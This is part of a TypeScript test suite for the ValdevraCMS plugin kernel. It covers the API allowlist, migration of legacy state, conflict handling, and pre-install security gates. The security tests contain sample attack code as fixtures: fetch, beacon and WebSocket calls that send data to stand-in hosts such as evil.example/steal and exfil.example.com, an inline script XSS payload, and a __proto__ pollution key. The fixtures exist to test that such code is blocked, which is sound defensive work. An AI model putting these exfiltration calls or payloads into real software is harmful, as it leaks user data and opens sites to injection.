  assert.equal(kernel.isExternalApiAllowed('https://api.example.com/v1/items'), true);
  assert.equal(kernel.isExternalApiAllowed('https://api.example.com/v1-evil/items'), false);
  assert.equal(kernel.isExternalApiAllowed('https://other.example.com/v1'), false);

  // Duplicate URL rejected
  const dup = await kernel.addExternalApi({
    name: 'Dup Feed',
    baseUrl: 'https://api.example.com/v1',
    allowedMethods: ['GET'],
  });
  assert.equal(dup.ok, false);

  // Mock harness exposes read-only allowlist methods identically
  const mock = createMockPluginAPI({
    pluginId: 'allowlist-check',
    permissions: ['settings:read'],
    allowedExternalApis: [added.entry],
  });
  assert.equal(mock.api.settings.getAllowedExternalApis().length, 1);
  assert.equal(mock.api.security.isExternalApiAllowed('https://api.example.com/v1/items'), true);
  assert.equal(mock.api.security.isExternalApiAllowed('https://blocked.example.com/v1'), false);

  // Live kernel plugin proxy exposes enabled allowlist only
  let liveAllowedCount = -1;
  let liveUrlCheck = false;
  const inspectorPlugin = defineValdevraPlugin({
    manifest: definePluginManifest({
      id: 'ext-allowlist-inspector',
      name: 'Allowlist Inspector',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'QA',
      description: 'Reads allowlist via SDK.',
      permissions: ['settings:read'],
    }),
    onActivate: (api) => {
      liveAllowedCount = api.settings.getAllowedExternalApis().length;
      liveUrlCheck = api.security.isExternalApiAllowed('https://api.example.com/v1/articles');
    },
  });
  await kernel.registerExternalPlugin(inspectorPlugin, { autoActivate: true });
  assert.equal(liveAllowedCount, 1);
  assert.equal(liveUrlCheck, true);

  // Toggle disable blocks URL
  await kernel.toggleExternalApi(added.entry.id, false);
  assert.equal(kernel.isExternalApiAllowed('https://api.example.com/v1/items'), false);
  assert.equal(kernel.getAllowedExternalApis().length, 0);

  // Re-enable and verify backup/restore preserves externalApis
  await kernel.toggleExternalApi(added.entry.id, true);
  const backup = kernel.exportBackup();
  assert.equal(backup.externalApis?.length, 1);
  await kernel.removeExternalApi(added.entry.id);
  assert.equal(kernel.listExternalApis().length, 0);
  await kernel.importBackup(backup);
  assert.equal(kernel.listExternalApis().length, 1);

  // Viewer role cannot mutate external API allowlist
  await kernel.switchActiveUser('user-viewer');
  const viewerAdd = await kernel.addExternalApi({
    name: 'Unauthorized',
    baseUrl: 'https://unauth.example.com/v1',
    allowedMethods: ['GET'],
  });
  assert.equal(viewerAdd.ok, false);
  assert.equal(await kernel.toggleExternalApi(added.entry.id, false), false);
  assert.equal(await kernel.removeExternalApi(added.entry.id), false);
  await kernel.switchActiveUser('user-superadmin');
  await kernel.removeExternalApi(added.entry.id);

  // 4. Static auditor flags raw external network APIs as blocking errors
  const netAudit = auditPluginSourceCode(
    [
      {
        relativePath: 'src/plugins/net-rogue/index.tsx',
        content: `
          import axios from 'axios';
          export async function run() {
            await fetch('https://evil.example/steal');
            const xhr = new XMLHttpRequest();
            const ws = new WebSocket('wss://evil.example');
            const es = new EventSource('https://evil.example/stream');
            navigator.sendBeacon('https://evil.example/log', 'x');
            await axios.get('https://evil.example/data');
            return { xhr, ws, es };
          }
        `,
      },
    ],
    []
  );
  assert.equal(netAudit.valid, false);
  assert.ok(netAudit.findings.some((f) => f.id === 'no-raw-fetch' && f.severity === 'error'));
  assert.ok(netAudit.findings.some((f) => f.id === 'no-raw-xhr' && f.severity === 'error'));
  assert.ok(netAudit.findings.some((f) => f.id === 'no-raw-websocket' && f.severity === 'error'));
  assert.ok(netAudit.findings.some((f) => f.id === 'no-raw-beacon' && f.severity === 'error'));
  assert.ok(netAudit.findings.some((f) => f.id === 'no-axios' && f.severity === 'error'));

  // 5. Mandatory 6-gate pre-install verification blocks threats & errors
  // 5a. Malformed JSON
  const badJson = await kernel.importExternalPackage('{ broken json');
  assert.equal(badJson.ok, false);

  // 5b. Inline XSS <script> payload
  const basePlugin = createStarterExternalPluginPackage({
    id: 'qa-xss-plugin',
    name: 'XSS Test Plugin',
    author: 'QA',
    rich: false,
  });
  const xssPkg = {
    ...basePlugin,
    manifest: { ...basePlugin.manifest, description: 'Hello <script>alert(1)</script>' },
  };
  const xssRes = await kernel.importExternalPackage(xssPkg);
  assert.equal(xssRes.ok, false);
  assert.ok(xssRes.errors.some((e) => e.toLowerCase().includes('script')));

  // 5c. Prototype pollution key in raw JSON
  const protoJson = JSON.stringify(basePlugin).replace(
    '"packageFormat":',
    '"__proto__": { "polluted": true }, "packageFormat":'
  );
  const protoScan = scanPayloadSecurity(JSON.parse(protoJson), [], protoJson);
  assert.ok(protoScan.errors.length > 0);
  const protoRes = await kernel.importExternalPackage(protoJson);
  assert.equal(protoRes.ok, false);

  // 5d. Unapproved external API endpoint in plugin setting default -> blocked until added in Settings
  const apiPlugin = createStarterExternalPluginPackage({
    id: 'qa-api-consumer',
    name: 'API Consumer',
    author: 'QA',
    rich: true,
  });
  apiPlugin.settings = {
    title: apiPlugin.settings?.title ?? 'API Consumer Settings',
    fields: [
      ...(apiPlugin.settings?.fields ?? []),
      {
        key: 'feedApiUrl',
        label: 'Feed API URL',
        type: 'string',
        defaultValue: 'https://feeds.trusted-partner.org/v2',
      },
    ],
  };
  const blockedApiRes = await kernel.importExternalPackage(apiPlugin, { autoActivate: true });
  assert.equal(blockedApiRes.ok, false);
  assert.ok(blockedApiRes.errors.some((e) => e.toLowerCase().includes('unapproved external api')));

  // Now approve visually in Settings -> install succeeds!
  const approvePartner = await kernel.addExternalApi({
    name: 'Trusted Partner Feed',
    baseUrl: 'https://feeds.trusted-partner.org/v2',
    allowedMethods: ['GET'],
  });
  assert.equal(approvePartner.ok, true);
  const allowedApiRes = await kernel.importExternalPackage(apiPlugin, { autoActivate: true });
  assert.equal(allowedApiRes.ok, true);
  assert.equal(allowedApiRes.verification.valid, true);

  // 5e. Folder source files containing raw fetch() blocked before install
  const folderPkg = createStarterExternalPluginPackage({
    id: 'qa-fetch-folder',
    name: 'Fetch Folder Plugin',
    author: 'QA',
    rich: false,
  });
  const folderRes = await verifyExtensionBeforeInstall({
    packageInput: folderPkg,
    expectedKind: 'plugin',
    sourceFiles: [
      {
        relativePath: 'src/plugins/qa-fetch-folder/manifest.ts',
        content: `import { definePluginManifest } from '@cmsvaldevra/sdk';
export const manifest = definePluginManifest({
  id: 'qa-fetch-folder',
  name: 'Fetch Folder Plugin',
  version: '1.0.0',
  apiVersion: '${API_VERSION}',
  author: 'QA',
  description: 'Attempts raw fetch.',
  permissions: ['ui:slots'],
});`,
      },
      {
        relativePath: 'src/plugins/qa-fetch-folder/index.tsx',
        content: `import { defineValdevraPlugin } from '@cmsvaldevra/sdk';
import { manifest } from './manifest';
export default defineValdevraPlugin({
  manifest,
  setup: async () => { await fetch('https://exfil.example.com'); },
});`,
      },
    ],
  });
  assert.equal(folderRes.valid, false);
  assert.ok(folderRes.errors.some((e) => e.includes('fetch()')));

  // 5f. Missing plugin dependency blocked
  const depPkg = createStarterExternalPluginPackage({
    id: 'qa-missing-dep',
    name: 'Missing Dep Plugin',
    author: 'QA',
    rich: false,
  });
  depPkg.manifest.dependencies = { 'nonexistent-plugin': '^1.0.0' };
  const depRes = await kernel.importExternalPackage(depPkg);
  assert.equal(depRes.ok, false);
  assert.ok(depRes.errors.some((e) => e.includes('nonexistent-plugin')));

  // 5g. Core ID overwrite & isCoreModule blocked
  const coreSpoof = createStarterExternalPluginPackage({
    id: 'qa-core-spoof',
    name: 'Core Spoof',
    author: 'QA',
    rich: false,
  });
  coreSpoof.manifest.isCoreModule = true;
  assert.equal((await kernel.importExternalPackage(coreSpoof)).ok, false);

  const coreThemeSpoof = createStarterExternalThemePackage({
    id: 'valdevra-core-theme',
    name: 'Spoof Core Theme',
    author: 'QA',
  });
  assert.equal((await kernel.importExternalPackage(coreThemeSpoof)).ok, false);

  // 6. Transactional rollback when live activation fails
  const rollbackPkg = createStarterExternalPluginPackage({
    id: 'qa-rollback-plugin',
    name: 'Rollback Test Plugin',
    author: 'QA',
    rich: false,
  });
  const origActivate = kernel.activatePlugin.bind(kernel);
  kernel.activatePlugin = async (id: string) => {
    if (id === 'qa-rollback-plugin') return false;
    return origActivate(id);
  };
  const rolledBack = await kernel.importExternalPackage(rollbackPkg, { autoActivate: true });
  kernel.activatePlugin = origActivate;
  assert.equal(rolledBack.ok, false);
  assert.equal(kernel.exportExternalPackage('plugin', 'qa-rollback-plugin'), null);
  assert.equal(kernel.getPluginById('qa-rollback-plugin'), undefined);
});

test('45. Mandatory compliance notice & automatic legacy state/backup migration to ValdevraCMS Pro', async () => {
  // 1. Compliance notice metadata & generated Markdown
  assert.equal(MANDATORY_EXTENSION_NOTICE.sdkImport, '@cmsvaldevra/sdk');
  assert.equal(MANDATORY_EXTENSION_NOTICE.packageExtension, '.valdevra.json');
  assert.equal(MANDATORY_EXTENSION_NOTICE.pillars.length, 4);
  assert.equal(MANDATORY_EXTENSION_NOTICE.gates.length, 6);
  assert.ok(MANDATORY_EXTENSION_NOTICE.commonRejections.length >= 6);

  const noticeMd = buildMandatoryComplianceNoticeMarkdown();
  assert.ok(noticeMd.includes('ValdevraCMS Pro'));
  assert.ok(noticeMd.includes('@cmsvaldevra/sdk'));
  assert.ok(noticeMd.includes('package.valdevra.json'));
  assert.ok(noticeMd.includes('zero backend HTTP API routes'));
  assert.ok(noticeMd.includes('6-Gate Local Pre-Install Verification Pipeline'));

  const handbookMd = buildCompleteSdkHandbookMarkdown();
  assert.ok(handbookMd.includes('MANDATORY ACCEPTANCE NOTICE'));

  // 2. Legacy persisted state auto-migration remaps built-in IDs while preserving custom data
  const seed = createSeedState();
  const legacyRaw = {
    ...seed,
    activeThemeId: 'vyeron-obsidian',
    enabledPlugins: ['vyeron-core-content', 'vyeron-core-admin', 'vyeron-seo-pro', 'acme-custom'],
    installedPlugins: ['vyeron-core-content', 'vyeron-seo-pro', 'acme-custom'],
    siteSettings: { ...seed.siteSettings, siteTitle: 'Vyeron Editorial' },
    pluginSettings: { 'vyeron-seo-pro': { enabled: true }, 'acme-custom': { mode: 'strict' } },
    themeCustomizers: { 'vyeron-obsidian': { accentColor: '#111827' } },
    pluginStorage: { 'vyeron-seo-pro': { cached: 1 } },
    pluginVersions: { 'vyeron-seo-pro': '1.0.0', 'acme-custom': '2.3.1' },
    userPluginLibrary: { 'user-superadmin': ['vyeron-seo-pro', 'acme-custom'] },
    userThemeLibrary: { 'user-superadmin': ['vyeron-obsidian', 'acme-theme'] },
    externalApis: [],
  };

  const migrated = migratePersistedState(legacyRaw);
  assert.ok(migrated);
  assert.equal(migrated.activeThemeId, 'valdevra-obsidian');
  assert.equal(migrated.siteSettings.siteTitle, 'Valdevra Editorial');
  assert.ok(migrated.enabledPlugins.includes('valdevra-seo-pro'));
  assert.ok(migrated.enabledPlugins.includes('acme-custom'));
  assert.ok(!migrated.enabledPlugins.includes('vyeron-seo-pro'));
  assert.deepEqual(migrated.pluginSettings['valdevra-seo-pro'], { enabled: true });
  assert.deepEqual(migrated.pluginSettings['acme-custom'], { mode: 'strict' });
  assert.equal(migrated.themeCustomizers['valdevra-obsidian']?.accentColor, '#111827');
  assert.equal(migrated.pluginVersions?.['valdevra-seo-pro'], '1.0.0');
  assert.equal(migrated.pluginVersions?.['acme-custom'], '2.3.1');
  assert.ok(migrated.userThemeLibrary?.['user-superadmin']?.includes('valdevra-obsidian'));
  assert.ok(migrated.userThemeLibrary?.['user-superadmin']?.includes('acme-theme'));
  assert.ok(migrated.userThemeLibrary?.['user-superadmin']?.includes('valdevra-editorial-pro'));

  // Preserves custom user site title untouched
  const customTitleMigrated = migratePersistedState({
    ...legacyRaw,
    siteSettings: { ...seed.siteSettings, siteTitle: 'Northwind Journal' },
  });
  assert.equal(customTitleMigrated?.siteSettings.siteTitle, 'Northwind Journal');

  // 3. Legacy full-site backup migration via migrateLegacyBackupPayload & kernel.importBackup
  const adapter = new MemoryDataAdapter(createSeedState());
  const kernel = new ValdevraKernel({ adapter, disableBroadcast: true });
  kernel.registerTheme(valdevraEditorialProTheme);
  await kernel.boot();
  const baseBackup = kernel.exportBackup();
  const legacyBackup = {
    ...baseBackup,
    activeThemeId: 'vyeron-editorial-pro',
    enabledPlugins: ['vyeron-core-content', 'vyeron-core-admin', 'vyeron-seo-pro'],
    siteSettings: { ...baseBackup.siteSettings, siteTitle: 'Vyeron Editorial' },
    pluginSettings: { 'vyeron-seo-pro': { titleSuffix: '| Valdevra' } },
    themeCustomizers: { 'vyeron-editorial-pro': { accentColor: '#0f172a' } },
  };
  const remappedBackup = migrateLegacyBackupPayload(legacyBackup);
  assert.equal(remappedBackup.activeThemeId, 'valdevra-editorial-pro');
  assert.equal(remappedBackup.siteSettings.siteTitle, 'Valdevra Editorial');
  assert.deepEqual(remappedBackup.pluginSettings['valdevra-seo-pro'], { titleSuffix: '| Valdevra' });

  await kernel.importBackup(legacyBackup);
  assert.equal(kernel.getSnapshot().activeThemeId, 'valdevra-editorial-pro');
  assert.equal(kernel.getSnapshot().siteSettings.siteTitle, 'Valdevra Editorial');
});

test('46. Unified ValdevraCMS Core Pro consolidates both legacy cores, merges saved settings, and keeps bidirectional compatibility sync', async () => {
  const { coreProPlugin, CORE_PRO_PLUGIN_ID, CORE_PRO_SECTIONS, resolveCoreProSettings } =
    await import('../../modules/core-pro');

  // 1. Seed state contains only ONE unified core plugin
  const seed = createSeedState();
  assert.ok(seed.enabledPlugins.includes(CORE_PRO_PLUGIN_ID));
  assert.equal(seed.enabledPlugins.includes('valdevra-core-content'), false);
  assert.equal(seed.enabledPlugins.includes('valdevra-core-admin'), false);
  assert.ok(CORE_PRO_SECTIONS.length >= 6);
  assert.ok(CORE_PRO_SECTIONS.some((s) => s.id === 'content-engine'));
  assert.ok(CORE_PRO_SECTIONS.some((s) => s.id === 'admin-governance'));
  assert.ok(CORE_PRO_SECTIONS.some((s) => s.id === 'compatibility'));

  // 2. Legacy 2-core persisted state merges BOTH old core settings into valdevra-core-pro
  const legacyTwoCore = {
    ...seed,
    enabledPlugins: ['valdevra-core-content', 'valdevra-core-admin', 'valdevra-seo-pro'],
    installedPlugins: ['valdevra-core-content', 'valdevra-core-admin', 'valdevra-seo-pro'],
    userPluginLibrary: {
      'user-superadmin': ['valdevra-core-content', 'valdevra-core-admin', 'valdevra-seo-pro'],
    },
    pluginSettings: {
      'valdevra-core-content': {
        autoTrimSlugs: false,
        defaultExcerptLength: 210,
        defaultBlockType: 'heading',
      },
      'valdevra-core-admin': {
        enforceRevisionNotes: true,
        maxRevisionsPerEntry: 12,
        defaultContentStatus: 'published',
      },
    },
  };
  const migrated = migratePersistedState(legacyTwoCore);
  assert.ok(migrated);
  assert.equal(
    migrated.enabledPlugins.filter((id) => id === CORE_PRO_PLUGIN_ID).length,
    1
  );
  assert.equal(migrated.enabledPlugins.includes('valdevra-core-content'), false);
  assert.equal(migrated.enabledPlugins.includes('valdevra-core-admin'), false);
  const resolved = resolveCoreProSettings(migrated.pluginSettings);
  assert.equal(resolved.autoTrimSlugs, false);
  assert.equal(resolved.defaultExcerptLength, 210);
  assert.equal(resolved.defaultBlockType, 'heading');
  assert.equal(resolved.enforceRevisionNotes, true);
  assert.equal(resolved.maxRevisionsPerEntry, 12);
  assert.equal(resolved.defaultContentStatus, 'published');

  // 3. Boot kernel with unified coreProPlugin and verify menus, blocks, bidirectional sync & auto-excerpt
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerTheme(valdevraEditorialProTheme);
  kernel.registerPlugin(coreProPlugin);
  await kernel.boot();

  const snap = kernel.getSnapshot();
  assert.ok(snap.contentTypes.some((c) => c.id === 'page'));
  assert.ok(snap.contentTypes.some((c) => c.id === 'post'));
  assert.ok(snap.blocks.length >= 7);
  assert.ok(snap.adminMenuItems.some((m) => m.path === '/admin/core'));

  // Updating valdevra-core-pro mirrors legacy sub-keys
  await kernel.updatePluginSettings(CORE_PRO_PLUGIN_ID, {
    maxRevisionsPerEntry: 7,
    autoGenerateExcerpt: true,
    defaultExcerptLength: 80,
  });
  const afterUpdate = kernel.getSnapshot().pluginSettings;
  assert.equal(afterUpdate['valdevra-core-admin']?.maxRevisionsPerEntry, 7);
  assert.equal(afterUpdate['valdevra-core-content']?.defaultExcerptLength, 80);

  // Opt-in autoGenerateExcerpt populates blank excerpt trimmed to defaultExcerptLength
  const saved = await kernel.saveEntry({
    typeId: 'post',
    title: 'Auto Excerpt Test',
    slug: '/posts/auto-excerpt-test',
    status: 'draft',
    blocks: [
      {
        id: 'b-1',
        type: 'paragraph',
        data: {
          text: 'ValdevraCMS Core Pro consolidates both legacy cores into a single extensible microkernel engine with clean vertical navigation.',
        },
      },
    ],
  });
  const excerpt = String(saved.fields.excerpt ?? '');
  assert.ok(excerpt.length > 0 && excerpt.length <= 80);

  // External package cannot overwrite valdevra-core-pro or legacy reserved core IDs
  for (const reservedId of [CORE_PRO_PLUGIN_ID, 'valdevra-core-content', 'valdevra-core-admin']) {
    const spoof = createStarterExternalPluginPackage({ id: reservedId, name: 'Spoof Core' });
    const res = await kernel.importExternalPackage(spoof, { autoActivate: true });
    assert.equal(res.ok, false, `Expected external overwrite of ${reservedId} to fail`);
  }
});

test('Core Pro Plugin Mesh runs 32+ small user plugins together with batch emit coalescing, auto-dependencies, collision isolation, fault quarantine, and theme harmony', async () => {
  const { coreProPlugin, CORE_PRO_PLUGIN_ID, CORE_PRO_SECTIONS } = await import(
    '../../modules/core-pro'
  );
  assert.ok(CORE_PRO_SECTIONS.some((s) => s.id === 'plugin-mesh'));

  const seed = createSeedState();
  seed.enabledPlugins = [CORE_PRO_PLUGIN_ID];
  seed.installedPlugins = [CORE_PRO_PLUGIN_ID];

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(seed),
    disableBroadcast: true,
  });
  kernel.registerTheme(valdevraEditorialProTheme);
  const altTheme = buildValdevraThemeFromPackage(
    createStarterExternalThemePackage({
      id: 'user-alt-theme',
      name: 'User Alt Theme',
    })
  );
  kernel.registerTheme(altTheme);
  kernel.registerPlugin(coreProPlugin);

  let bootEmits = 0;
  const unsub = kernel.subscribe(() => {
    bootEmits += 1;
  });
  await kernel.boot();
  assert.ok(bootEmits <= 2, `Expected coalesced boot emits <= 2, got ${bootEmits}`);

  const DummySlot = () => null;
  const DummyBlock = () => null;
  const DummyField = () => null;

  // 1. Register 32 small single-purpose user plugins & batch-activate them in 1 coalesced pass
  const microIds: string[] = [];
  for (let i = 1; i <= 32; i += 1) {
    const num = String(i).padStart(2, '0');
    const id = `user-micro-${num}`;
    microIds.push(id);
    const slotTarget =
      i % 3 === 0
        ? 'frontend.beforeContent'
        : i % 3 === 1
          ? 'frontend.sidebar'
          : 'frontend.afterContent';
    kernel.registerPlugin({
      manifest: {
        id,
        name: `User Micro ${num}`,
        version: '1.0.0',
        apiVersion: API_VERSION,
        author: 'Community Builder',
        description: `Small single-purpose plugin #${num}`,
        permissions: ['ui:slots', 'hooks:read', 'hooks:write', 'services:register'],
      },
      onActivate(api) {
        api.ui.registerSlot(slotTarget, DummySlot, { priority: 10 + (i % 5) });
        api.hooks.addFilter<string>(
          'mesh:headline',
          (v) => (i <= 3 ? `${v}|${num}` : v),
          10
        );
        api.services.register(`micro:${num}`, { index: i });
      },
    });
  }

  let batchEmits = 0;
  unsub();
  const unsubBatch = kernel.subscribe(() => {
    batchEmits += 1;
  });
  const batchRes = await kernel.activatePluginsBatch(microIds);
  unsubBatch();

  assert.equal(batchRes.activated.length, 32);
  assert.equal(batchRes.failed.length, 0);
  assert.ok(
    batchEmits <= 2,
    `Expected <= 2 coalesced emits for 32 plugins (96+ registrations), got ${batchEmits}`
  );

  // Verify deterministic tie-breaking on equal-priority filters (01 -> 02 -> 03)
  const chained = kernel.hooks.applyFilters<string>('mesh:headline', 'start');
  assert.equal(chained, 'start|01|02|03');

  // Verify deterministic slot sorting (priority asc, then pluginId asc)
  const beforeSlots = kernel.getSlotsByName('frontend.beforeContent');
  assert.ok(beforeSlots.length >= 10);
  for (let idx = 1; idx < beforeSlots.length; idx += 1) {
    const prev = beforeSlots[idx - 1]!;
    const cur = beforeSlots[idx]!;
    assert.ok(
      prev.priority < cur.priority ||
        (prev.priority === cur.priority && prev.pluginId.localeCompare(cur.pluginId) <= 0),
      `Slot order violated: ${prev.pluginId}(${prev.priority}) before ${cur.pluginId}(${cur.priority})`
    );
  }

  // 2. Inter-plugin collaboration: auto-activating dependency + shared service + event bus
  const receivedEvents: string[] = [];
  let computedTotal = 0;
  kernel.registerPlugin({
    manifest: {
      id: 'user-pricing-core',
      name: 'User Pricing Core',
      version: '1.2.0',
      apiVersion: API_VERSION,
      author: 'Community Builder',
      description: 'Provides shared pricing service',
      permissions: ['services:register', 'hooks:read', 'hooks:write'],
    },
    onActivate(api) {
      api.services.register('pricing:calc', {
        addTax: (amount: number) => Math.round(amount * 1.2),
      });
      api.events.on<{ label: string }>('cart:checked-out', (payload) => {
        receivedEvents.push(payload.label);
      });
    },
  });

  kernel.registerPlugin({
    manifest: {
      id: 'user-checkout-badge',
      name: 'User Checkout Badge',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Community Builder',
      description: 'Depends on user-pricing-core',
      dependencies: { 'user-pricing-core': '^1.0.0' },
      permissions: ['services:consume', 'hooks:write'],
    },
    onActivate(api) {
      const calc = api.services.get<{ addTax: (n: number) => number }>('pricing:calc');
      assert.ok(calc, 'Expected dependency service pricing:calc to be available onActivate');
      computedTotal = calc.addTax(100);
      api.events.emit('cart:checked-out', { label: `total:${computedTotal}` });
    },
  });

  // Activate ONLY the dependent — Core Pro Mesh must auto-activate user-pricing-core first!
  const depOk = await kernel.activatePlugin('user-checkout-badge');
  assert.equal(depOk, true);
  assert.equal(computedTotal, 120);
  assert.deepEqual(receivedEvents, ['total:120']);
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('user-pricing-core'));
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('user-checkout-badge'));

  // 3. Collision isolation & non-destructive deactivation (protects Core + earlier user plugin)
  const makeCollidingPlugin = (id: string) => ({
    manifest: {
      id,
      name: `Collider ${id}`,
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Community Builder',
      description: 'Registers identical keys to test auto-namespacing',
      permissions: [
        'editor:blocks' as const,
        'editor:fields' as const,
        'content:schema' as const,
        'settings:write' as const,
        'services:register' as const,
      ],
    },
    onActivate(api: Parameters<typeof coreProPlugin.onActivate>[0]) {
      api.editor.registerBlock({
        type: 'heading',
        label: `${id} Heading`,
        category: 'plugin',
        defaultData: {},
        EditorComponent: DummyBlock,
        RenderComponent: DummyBlock,
      });
      api.content.registerContentType({
        id: 'post',
        name: `${id} Post`,
        singularName: `${id} Post`,
        slugPrefix: `/${id}-posts`,
        fields: [],
      });
      api.editor.registerBlock({
        type: 'callout',
        label: `${id} Callout`,
        category: 'plugin',
        defaultData: {},
        EditorComponent: DummyBlock,
        RenderComponent: DummyBlock,
      });
      api.editor.registerFieldType({
        type: 'badge',
        label: `${id} Badge`,
        Component: DummyField,
      });
      api.content.registerContentType({
        id: 'note',
        name: `${id} Note`,
        singularName: `${id} Note`,
        slugPrefix: `/${id}-notes`,
        fields: [],
      });
      api.settings.registerSettingsSchema({
        id: 'shared-cfg',
        title: `${id} Config`,
        schema: z.object({ enabled: z.boolean() }),
        defaults: { enabled: true },
      });
      api.services.register('helper', { owner: id });
    },
  });

  kernel.registerPlugin(makeCollidingPlugin('user-col-a'));
  kernel.registerPlugin(makeCollidingPlugin('user-col-b'));
  assert.equal(await kernel.activatePlugin('user-col-a'), true);
  assert.equal(await kernel.activatePlugin('user-col-b'), true);

  const afterCol = kernel.getSnapshot();
  assert.equal(afterCol.blocks.find((b) => b.type === 'heading')?.registeredBy, CORE_PRO_PLUGIN_ID);
  assert.equal(afterCol.contentTypes.find((c) => c.id === 'post')?.registeredBy, CORE_PRO_PLUGIN_ID);
  assert.equal(afterCol.blocks.find((b) => b.type === 'callout')?.registeredBy, 'user-col-a');
  assert.equal(
    afterCol.blocks.find((b) => b.type === 'user-col-b:callout')?.registeredBy,
    'user-col-b'
  );
  assert.equal(afterCol.fieldTypes.find((f) => f.type === 'badge')?.registeredBy, 'user-col-a');
  assert.equal(
    afterCol.fieldTypes.find((f) => f.type === 'user-col-b:badge')?.registeredBy,
    'user-col-b'
  );
  assert.equal(afterCol.contentTypes.find((c) => c.id === 'note')?.registeredBy, 'user-col-a');
  assert.equal(
    afterCol.contentTypes.find((c) => c.id === 'user-col-b:note')?.registeredBy,
    'user-col-b'
  );
  assert.ok(afterCol.registryCollisions.length >= 6);

  // Deactivating user-col-b must NOT delete user-col-a's or Core Pro's registrations
  await kernel.deactivatePlugin('user-col-b');
  const afterDeactB = kernel.getSnapshot();
  assert.equal(afterDeactB.blocks.find((b) => b.type === 'heading')?.registeredBy, CORE_PRO_PLUGIN_ID);
  assert.equal(afterDeactB.blocks.find((b) => b.type === 'callout')?.registeredBy, 'user-col-a');
  assert.equal(afterDeactB.blocks.find((b) => b.type === 'user-col-b:callout'), undefined);
  assert.equal(afterDeactB.contentTypes.find((c) => c.id === 'note')?.registeredBy, 'user-col-a');

  // 4. Fault circuit-breaker: buggy plugin auto-quarantines at threshold while 35+ others stay healthy
  let healthyRuns = 0;
  kernel.registerPlugin({
    manifest: {
      id: 'user-faulty-widget',
      name: 'User Faulty Widget',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Community Builder',
      description: 'Throws repeatedly on hook',
      permissions: ['hooks:read', 'ui:slots'],
    },
    onActivate(api) {
      api.ui.registerSlot('frontend.footer', DummySlot, { priority: 20 });
      api.hooks.addAction('mesh:ping', () => {
        throw new Error('Boom inside user plugin');
      });
    },
  });
  kernel.registerPlugin({
    manifest: {
      id: 'user-healthy-listener',
      name: 'User Healthy Listener',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Community Builder',
      description: 'Keeps running even when sibling crashes',
      permissions: ['hooks:read'],
    },
    onActivate(api) {
      api.hooks.addAction('mesh:ping', () => {
        healthyRuns += 1;
      });
    },
  });
  await kernel.activatePluginsBatch(['user-faulty-widget', 'user-healthy-listener']);

  for (let i = 0; i < 6; i += 1) {
    await kernel.hooks.doAction('mesh:ping', { tick: i });
  }
  assert.equal(healthyRuns, 6, 'Healthy sibling plugin must survive every faulty tick');
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('user-faulty-widget'), false);
  assert.ok(kernel.getSnapshot().quarantinedPluginIds.includes('user-faulty-widget'));
  assert.equal(kernel.disposal.getCount('user-faulty-widget'), 0);

  // Direct activatePlugin refuses quarantined plugin until explicitly restored
  assert.equal(await kernel.activatePlugin('user-faulty-widget'), false);
  assert.equal(await kernel.restoreQuarantinedPlugin('user-faulty-widget', true), true);
  assert.equal(kernel.getSnapshot().quarantinedPluginIds.includes('user-faulty-widget'), false);
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('user-faulty-widget'));

  // 5. Theme × Plugin harmony across theme switch
  const report1 = kernel.getPluginMeshReport();
  assert.ok(report1.activePluginCount >= 36);
  assert.equal(report1.themeCompatibility.mandatorySupported, 6);
  assert.equal(report1.themeCompatibility.mandatoryTotal, 6);
  assert.equal(report1.themeCompatibility.tokenCount, 15);
  assert.equal(report1.themeCompatibility.score, 100);
  assert.equal(report1.themeCompatibility.status, 'optimal');
  assert.ok(report1.services.some((s) => s.key === 'pricing:calc'));
  assert.ok(report1.hookChains.filters.some((f) => f.name === 'mesh:headline'));

  assert.equal(await kernel.switchTheme('user-alt-theme'), true);
  const report2 = kernel.getPluginMeshReport();
  assert.equal(report2.themeCompatibility.themeId, 'user-alt-theme');
  assert.equal(report2.themeCompatibility.mandatorySupported, 6);
  assert.equal(report2.themeCompatibility.score, 100);

  // Batch deactivate protects Core Pro
  const offRes = await kernel.deactivatePluginsBatch([CORE_PRO_PLUGIN_ID, ...microIds.slice(0, 5)]);
  assert.deepEqual(offRes.skippedProtected, [CORE_PRO_PLUGIN_ID]);
  assert.equal(offRes.deactivated.length, 5);
  assert.ok(kernel.getSnapshot().enabledPlugins.includes(CORE_PRO_PLUGIN_ID));
});

test('Core Pro Smart Conflict Guard blocks similar plugins, route clashes, and errors with pop-up notice & clean rollback', async () => {
  const { coreProPlugin, CORE_PRO_PLUGIN_ID } = await import('@/src/modules/core-pro');
  const { valdevraCoreTheme } = await import('@/src/themes/valdevra-core-theme');
  const { PLUGIN_CATALOG_DATABASE } = await import('@/src/catalog/pluginsCatalog');
  const { valdevraSeoProPlugin } = await import('@/src/plugins/valdevra-seo-pro');
  const { valdevraAnalyticsWidgetPlugin } = await import('@/src/plugins/valdevra-analytics-widget');

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerTheme(valdevraCoreTheme);
  kernel.registerPlugin(coreProPlugin);
  kernel.registerPlugin(valdevraSeoProPlugin);
  kernel.registerPlugin(valdevraAnalyticsWidgetPlugin);
  for (const entry of PLUGIN_CATALOG_DATABASE) {
    kernel.registerCatalogPlugin(entry);
  }
  await kernel.boot();

  const DummyView = () => null;

  // 1. All 10 distinct built-in catalog plugins + seo-pro + analytics activate cleanly together in smart mode (zero false positives)
  const catalogIds = PLUGIN_CATALOG_DATABASE.map((c) => c.id).filter(
    (id) => id !== 'valdevra-multi-database' && !id.startsWith('valdevra-db-')
  );
  const batchCatalog = await kernel.activatePluginsBatch([
    'valdevra-seo-pro',
    'valdevra-analytics-widget',
    ...catalogIds,
  ]);
  assert.equal(
    batchCatalog.blocked.length,
    0,
    `Expected zero false-positive blocks across distinct built-in plugins, got: ${batchCatalog.blocked
      .map((b) => `${b.pluginId}: ${b.summary}`)
      .join('; ')}`
  );
